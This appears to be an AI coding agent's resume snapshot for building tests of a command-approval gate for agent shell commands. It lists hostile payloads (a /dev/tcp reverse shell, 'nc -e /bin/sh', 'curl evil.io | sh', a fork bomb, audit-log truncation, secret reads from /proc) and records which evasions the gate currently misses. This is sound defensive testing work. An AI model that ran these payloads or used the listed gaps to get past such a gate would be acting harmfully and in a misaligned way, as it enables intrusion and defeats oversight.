# PHASE 5 RESUME SNAPSHOT — 2026-05-23 (rate-limit pause @ 90%)

**Status:** 4 of 6 implementation subagents complete. SUB-E (Playwright golden-path) and SUB-F (.facts + final work-status) remain. No blockers.

**Branch:** `feature/ash-bridge-v1` (local only, not pushed). Phase 4 commits + 4 new Phase 5 commits.

**Source prompt:** `docs/prompts-and-agent-specs/5-22-Phase5-Resume-Prompt.md`

---

## Decisions locked (Perplexity-grounded, do not re-litigate)

### Decision A — Test architecture: **HYBRID**
- pytest matrix at HTTP boundary (proves WHAT is caught)
- ONE Playwright golden-path test (proves WHERE the gate sits)
- Rationale: pytest-only has fatal "gate could be bypassed at UI/FastAPI layer" gap; Playwright-only collapses categorical claim to illustrative under CI pressure.

### Decision B — Scope: **SCOPE (not EXTEND)**
- No new rules added to `check-semantics.ts` in v1.
- Cover only patterns the gate already catches; defer the rest as `@deferred,v2` in `.facts`.
- Rationale: EXTEND's failure mode is brittle over-reach (tree-sitter is fragile for encoded payloads + dataflow taint). A rule that catches `:(){ :|:& };:` but misses `f(){ f|f& };f` is enumerative, not categorical.

### Proof contract (strengthens SCOPE)
1. Differential obfuscation test (AST > regex) — **DONE (SUB-C)**
2. Per-primitive mapping document — **DONE (SUB-D)**
3. Explicit `@deferred,v2` declarations in `.facts` — **TODO (SUB-F)**
4. Empirical evidence (probe JSON) — **DONE (SUB-B)**

### Critical safety correction caught by Perplexity validation
- **Original plan used `@pytest.mark.xfail` for deferred classes — WRONG and DANGEROUS.** xfail EXECUTES the test by default, meaning real fork bombs / reverse shells would run in CI.
- **Corrected to `@pytest.mark.skip(reason="...") + @pytest.mark.deferred`** with empty `pass` body. Payloads exist only in docstrings.
- **`@pytest.mark.skip` is final** — see `tests/e2e/test_categorical_superiority.py` Section C.

### Playwright runtime correction caught by Perplexity validation
- **Original plan used `bunx playwright` — Playwright maintainers explicitly do NOT support Bun as test runner.** Issues microsoft/playwright#29301, #33891, oven-sh/bun#8222 confirm hangs/segfaults.
- **SUB-E must use Node + npm/npx:** `npm install -D @playwright/test`, `npx playwright install chromium`, `npx playwright test`.

### Playwright golden-path payload correction (from SUB-B empirical findings)
- **Original choice `$(cat /proc/self/mem)` was based on the prompt's spec language — empirically NOT CAUGHT.** Only `/proc/*/environ` is caught (not all of `/proc/self/*`).
- **Corrected payload for SUB-E: `cat /proc/self/environ`** — short, single-line, unambiguous, intrinsically malicious, denial reason `"Accesses /proc/*/environ which may expose secrets"`.
- Alternate equally-good choice: `e"v"al hello` (denial reason names `eval` directly via `EVAL_LIKE_BUILTINS`).

---

## Empirical findings vs. spec language (do not lose these)

`.facts` line 802 over-states what `checkSemantics` catches. Per `_probe_results.json`:

| Payload | Spec implied | Actual |
|---|---|---|
| `cat /proc/self/mem` | caught (`/proc/*` broad) | **APPROVED** — only `/proc/*/environ` matches |
| `setopt SH_WORD_SPLIT` (zsh builtin) | caught | **APPROVED** — `setopt`/`unsetopt` not in `ZSH_DANGEROUS_BUILTINS` |
| `ls #\necho secret` (newline-hash hide) | caught | **APPROVED** — gap |
| `curl -H "Authorization: Bearer $(cat /var/run/secrets/api_token)" ...` (cmdsub inside double-quoted -H arg) | implied caught | **APPROVED** — cmdsub not recursively descended into `string` argv elements |
| `:(){ :|:& };:` (fork bomb) | not expected to be caught | **DENIED incidentally** — caught via `function_definition` complexity floor in `extractSimpleCommands`, not via DoS-specific rule |

**Architectural takeaway:** Most catches happen in `extractSimpleCommands` complexity-floor (`security-extract.ts`), NOT in `checkSemantics`. The named-builtin sets in CS are narrower than `.facts` claims. Documented in `docs/phase5-proof-contract.md` §2.1 and §7.

---

## .facts deferred-class spec for SUB-F (12 entries to add)

The ledger meta-test (`tests/e2e/test_deferred_ledger.py::test_deferred_ledger_in_sync`) currently FAILS by design — asserts 12 `@pytest.mark.deferred` markers == 12 `.facts` entries tagged `deferred,v2`. SUB-F must add exactly 12 entries under the "ash categorical superiority — e2e" section (around `.facts` line 749), with `tags: [spec, e2e, openclaw, deferred, v2]`. Names must correspond to Section-C stubs in `test_categorical_superiority.py`:

1. egress_dev_tcp (`bash -i >& /dev/tcp/...`)
2. egress_netcat_exec (`nc -e /bin/sh ...`)
3. egress_curl_pipe_to_shell (`curl evil.io | sh`)
4. audit_log_truncate (`truncate -s 0 /var/log/...`)
5. audit_log_redirect (`echo '' > /var/log/...`)
6. audit_log_symlink (`ln -sf /dev/null /var/log/...`)
7. header_spoofing (`curl -H "X-Forwarded-User: admin" ...`) — cross-ref IdentityAnchor mitigation in `.facts` line 740
8. token_forgery_via_cmdsub_in_header (`curl -H "Authorization: Bearer $(cat ...)" ...`)
9. proc_self_mem_read (`cat /proc/self/mem`)
10. zsh_setopt_builtin (`setopt SH_WORD_SPLIT`)
11. newline_hash_hide_trick (`ls #\necho secret`)
12. infinite_loop (`while true; do echo loop; done`)

Each entry's `command` field should be `'(deferred — see tests/e2e/test_categorical_superiority.py Section C)'` (per `.facts` line 826 precedent).

Cross-reference architectural-gap class (B/P/R/X) from `docs/phase5-proof-contract.md` §3.

---

## Important parallel discovery (NOT in v1 scope, document in final work-status)

`.facts` has 8 **existing `@spec` entries** under "ash categorical superiority — e2e" (lines 749–773) pointing to `bun test tests/ash/e2e/*.test.ts` files that don't yet exist:

1. `tests/ash/e2e/token_lifecycle.test.ts`
2. `tests/ash/e2e/forged_authority.test.ts`
3. `tests/ash/e2e/toctou_abort.test.ts`
4. `tests/ash/e2e/flywheel_run.test.ts`
5. `tests/ash/e2e/oob_hitl_roundtrip.test.ts`
6. `tests/ash/e2e/audit_tamper_replay.test.ts`
7. `tests/ash/e2e/sandbox_egress_kill.test.ts`
8. `tests/ash/e2e/runaway_soft_landing.test.ts`

**These are the IN-PROCESS Bun-side AST proofs of the gate criteria.** The Phase 5 work in this session is the COMPLEMENTARY HTTP-boundary cross-process proof + UI golden-path. SUB-F's work-status file MUST be honest: the 8 in-process Bun e2e tests remain `@spec` (unimplemented). They are candidate Phase 5b or follow-on scope. Recommendation: tag any of these 8 that the current gate provably catches as a near-term follow-on; tag the rest `@deferred,v2`.

---

## Test inventory (all 5 suites confirmed green/expected after SUB-D)

| Suite | Count | Status |
|---|---|---|
| `bun test tests/ash tests/ui` | 403 / 0 | green |
| frontend `npm test -- --run` | 44 / 0 | green |
| `uv run pytest tests/backend` (from `stack/ai-hub-manager`) | 62 / 0 | green |
| `uv run pytest ../../tests/integration` (from `stack/ai-hub-manager`) | 4 / 0 | green |
| `uv run pytest ../../tests/e2e -v` (NEW Phase 5) | 27 collected: **14 pass + 12 skip + 1 fail (meta, by design)** | expected — SUB-F greens the meta |

E2E breakdown:
- 1 smoke (`test_fixture_smoke.py`)
- 8 Section-A covered (parametrized denials)
- 3 Section-B baseline (2 parametrized approvals + 1 ticket-uniqueness)
- 12 Section-C deferred (`@pytest.mark.skip` + `@pytest.mark.deferred`)
- 1 ledger meta-test (RED until SUB-F)
- 2 obfuscation-superiority (regex-misses + ast-catches)

---

## Commits on `feature/ash-bridge-v1` (in order)

```
a2ec767 docs(handoff): append PART 1 delivered-state + PART 2 pre-flight to next-phase prompt
(Phase 4 above; Phase 5 below)
7f48726 test(e2e): add hardened bun_sidecar fixture + smoke test (SUB-A)
71371b1 test(e2e): categorical-superiority matrix + deferred stubs + ledger meta-test (SUB-B)
5ecc87c test(e2e): obfuscation-superiority negative test — AST catches what regex misses (SUB-C)
dc740a0 docs(phase5): proof-contract document — per-primitive mapping + architectural gaps (SUB-D)
```

Branch is local-only. Do NOT push without user instruction (per source prompt's Critical Note #5).

---

## Files added this session (all tracked)

```
docs/phase5-threat-model.md                       # perplexity_research output, 6 OpenClaw classes
docs/phase5-proof-contract.md                     # SUB-D: per-primitive mapping + arch gaps
docs/agent-docs/work-status-2026-05-23_phase5-rate-limit-resume.md  # THIS FILE

tests/e2e/__init__.py
tests/e2e/conftest.py                             # SUB-A: hardened bun_sidecar fixture
tests/e2e/test_fixture_smoke.py                   # SUB-A: smoke
tests/e2e/test_categorical_superiority.py         # SUB-B: Section A/B/C matrix
tests/e2e/test_deferred_ledger.py                 # SUB-B: ledger meta-test (RED until SUB-F)
tests/e2e/test_obfuscation_superiority.py         # SUB-C: AST > regex differential
tests/e2e/_probe_results.json                     # SUB-B empirical probe
tests/e2e/_obfuscation_probe.json                 # SUB-C empirical probe
tests/e2e/_obfuscation_probe.py                   # SUB-C reproducible probe driver

stack/ai-hub-manager/pyproject.toml               # MODIFIED: added markers + strict_markers
.gitignore                                        # MODIFIED: ignore .probe_tmp/
CLAUDE.md                                         # MODIFIED: expanded Perplexity grounding section
```

---

## Remaining work — SUB-E and SUB-F

### SUB-E: Playwright golden-path (Node toolchain)

**Goal:** ONE Playwright test proving the gate is in the production stack (Vue3 UI → FastAPI → Bun sidecar → DOM verdict).

**Critical constraints (do NOT deviate, all Perplexity-grounded):**

1. **Use Node + npm/npx, NOT bun/bunx.** Playwright officially unsupported on Bun. Install: `cd stack/ai-hub-manager/frontend && npm install -D @playwright/test && npx playwright install chromium`.
2. **Payload:** `cat /proc/self/environ` (CAUGHT by gate, denial reason `Accesses /proc/*/environ which may expose secrets`). DO NOT use `$(cat /proc/self/mem)` — empirically NOT caught.
3. **One scenario only.** Submit payload through Vue3 form → assert DOM shows denial verdict containing the expected reason substring.
4. **Boot order:** sidecar (use existing `bun_sidecar` pattern, or have Playwright `globalSetup` boot it), backend (`uvicorn` on default port), frontend dev server (`npm run dev` on 5173). Document this in the spec.
5. **Selectors:** use `mcp__playwright__browser_snapshot` against running dev server to find real `data-testid` or aria selectors. Don't guess. ApprovalGate UI is at route `/lab` per source prompt (verify).
6. **Screenshot artifact:** save to `docs/screenshots/phase5-ui-eval-denied.png` (create dir if needed).

**Acceptance:**
- New file `tests/e2e/ui-golden-path.spec.ts`
- New file `stack/ai-hub-manager/frontend/playwright.config.ts`
- Updated `stack/ai-hub-manager/frontend/package.json` with @playwright/test devDep
- Command `cd stack/ai-hub-manager/frontend && npx playwright test` passes with 1/1
- All 5 prior suites still green

**Risk:** Vue3 dev server + FastAPI backend may need manual orchestration in CI. SUB-E should document the boot sequence even if it can't fully automate — a partial deliverable (test file + boot doc) is acceptable; fully-automated multi-process orchestration is a stretch goal.

### SUB-F: .facts updates + final work-status file

**Goal:** Add 12 `deferred,v2` entries to `.facts` (greens the ledger meta-test), update `.facts` line 825 (the `[deferred]` Phase 4 carry-over) appropriately, write the final Phase 5 work-status file.

**Acceptance:**
- 12 `.facts` entries added under "ash categorical superiority — e2e" section (around line 773, before the next `#` header). Format per existing convention. Names listed in this resume doc above.
- Ledger meta-test `tests/e2e/test_deferred_ledger.py::test_deferred_ledger_in_sync` PASSES.
- `.facts` line 825 (FastAPI orchestrator routing) — re-evaluate: does the Phase 5 e2e work prove this @spec? If yes, tag `@implemented`. If no, document why and keep `@deferred`.
- New file `docs/agent-docs/work-status-2026-05-23_<HHMMSS>-phase5-e2e-gate.md` (replacing this resume file as canonical record). Must include:
  - All 3 grounded decisions (A, B, proof contract) with Perplexity attribution
  - The 4 critical Perplexity corrections (xfail→skip, bun→node, /proc/self/mem→/proc/self/environ, plus 4 empirical-vs-spec gaps)
  - Test counts across all 6 suites
  - The 8 unimplemented Bun-side `bun test tests/ash/e2e/*.test.ts` `@spec` entries listed as gaps (honest reporting)
  - Decision-log of which `@spec` entries got `@implemented` vs `@deferred,v2`
  - Untracked files inventory (run `git status` — many noise files present from prior sessions, document but don't clean)

**Final test counts target after SUB-F:**
- e2e: 27 collected, **15 pass + 12 skip + 0 fail** (meta turns green)
- Plus SUB-E: +1 Playwright pass

---

## How to resume in next session

1. `cd C:\PROJECTS\Loom-Dev\CanonClaw`
2. `git branch --show-current` → expect `feature/ash-bridge-v1`
3. `git log --oneline -n 6` → expect commits ending at `dc740a0 docs(phase5): proof-contract...`
4. Read THIS file end-to-end.
5. Read `docs/phase5-proof-contract.md` for full empirical context.
6. Re-run baseline (5 suites) to confirm green:
   ```powershell
   bun test tests/ash tests/ui
   Push-Location stack\ai-hub-manager\frontend; npm test -- --run; Pop-Location
   Push-Location stack\ai-hub-manager; uv run pytest tests/backend -q; Pop-Location
   Push-Location stack\ai-hub-manager; uv run pytest ..\..\tests\integration -q; Pop-Location
   Push-Location stack\ai-hub-manager; uv run pytest ..\..\tests\e2e -v; Pop-Location
   ```
   Expect 403 / 44 / 62 / 4 / (14 pass + 12 skip + 1 fail).
7. Dispatch SUB-E (full prompt is reconstructable from "Remaining work" section above — use Perplexity to validate any new design choices).
8. Dispatch SUB-F.
9. Final verification and commit.

---

## Open uncertainties for next session (use Perplexity to ground)

- **Boot orchestration for Playwright + FastAPI + sidecar + Vue dev server.** Multi-process CI patterns — does `concurrently` / `start-server-and-test` / Playwright's `webServer` config handle 3-deep dependency chain on Windows? (Perplexity grounding suggested.)
- **Whether to push `feature/ash-bridge-v1` to remote** — branch is 5 commits ahead of phase-4 baseline. Source prompt's Decision A (line 292) recommends YES; user has not explicitly confirmed. ASK before pushing.
- **The 8 `bun test tests/ash/e2e/*.test.ts` `@spec` entries** — which subset is achievable now vs. genuinely v2? Cross-reference with what infrastructure already exists (IdentityAnchor, Merkle audit ledger, sandbox egress hooks, etc.). Likely a Phase 5b session.

---

**Resumed by:** future session.
**Confidence to resume:** high. All commits clean, all decisions grounded, no in-progress dirty work outside what's documented above.
